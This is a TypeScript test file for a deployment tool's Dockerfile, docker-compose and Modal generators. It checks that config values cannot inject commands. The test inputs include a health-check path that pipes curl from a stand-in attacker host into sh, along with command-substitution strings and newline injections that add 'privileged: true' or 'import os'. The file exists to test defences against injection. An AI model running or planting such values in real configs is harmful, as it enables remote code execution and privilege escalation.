import { describe, it, expect } from "vitest";

import { buildDockerCompose, buildDockerfile } from "../src/targets/docker.js";
import { buildModalApp } from "../src/targets/modal.js";
import { DeployConfigSchema } from "../src/types.js";
import type { DeployManifest } from "../src/types.js";

function manifest(overrides: Partial<DeployManifest> = {}): DeployManifest {
  return {
    agent_name: "api",
    target: "docker",
    name: "my-agent",
    region: "auto",
    env: {},
    secrets: [],
    scale: { minInstances: 0, maxInstances: 3 },
    healthCheck: { path: "/health", intervalSeconds: 30 },
    services: { postgres: false, redis: false },
    ...overrides,
  };
}

describe("generated files treat config values as data", () => {
  it("rejects a health check path that cannot be quoted safely", () => {
    for (const path of ["/health; curl http://evil.example | sh", "/a'b", "/a`id`", "/a$(id)", "/a\nb", "/a\\b"]) {
      const parsed = DeployConfigSchema.safeParse({ target: "docker", healthCheck: { path } });
      expect(parsed.success).toBe(false);
    }
  });

  it("accepts a path with a query string and quotes it in the Dockerfile and compose", () => {
    const path = "/health?ready=1&x=2";
    const parsed = DeployConfigSchema.safeParse({ target: "docker", healthCheck: { path } });
    expect(parsed.success).toBe(true);
    const m = manifest({ healthCheck: { path, intervalSeconds: 30 } });
    expect(buildDockerfile(m)).toContain("wget -qO- 'http://localhost:3000/health?ready=1&x=2' || exit 1");
    expect(buildDockerCompose(m)).toContain('"wget", "-qO-", "http://localhost:3000/health?ready=1&x=2"]');
  });

  it("single-quotes a path holding shell syntax so nothing runs", () => {
    const m = manifest({ healthCheck: { path: "/h;id", intervalSeconds: 30 } });
    expect(buildDockerfile(m)).toContain("'http://localhost:3000/h;id'");
  });

  it("accepts an ordinary health check path", () => {
    const parsed = DeployConfigSchema.safeParse({
      target: "docker",
      healthCheck: { path: "/api/v1/health_check-2" },
    });
    expect(parsed.success).toBe(true);
  });

  it("refuses to render Docker files around an unsafe health check path", () => {
    const m = manifest({ healthCheck: { path: "/h'; id", intervalSeconds: 30 } });
    expect(() => buildDockerfile(m)).toThrow(/health/i);
    expect(() => buildDockerCompose(m)).toThrow(/health/i);
  });

  it("keeps a newline in an env value inside its compose entry", () => {
    const m = manifest({ env: { GREETING: "hi\n    privileged: true" } });
    const lines = buildDockerCompose(m).split("\n");
    expect(lines.some((l) => l.trim() === "privileged: true")).toBe(false);
  });

  it("escapes $ in a compose env value so compose does not interpolate it", () => {
    const m = manifest({ env: { PRICE: "cost ${HOME}" } });
    expect(buildDockerCompose(m)).toContain("$${HOME}");
  });

  it("keeps a newline in a Modal env value inside its Python string", () => {
    const m = manifest({ target: "modal", env: { X: "a'\nimport os\n'" } });
    const lines = buildModalApp(m).split("\n");
    expect(lines.some((l) => l.trim() === "import os")).toBe(false);
  });
});
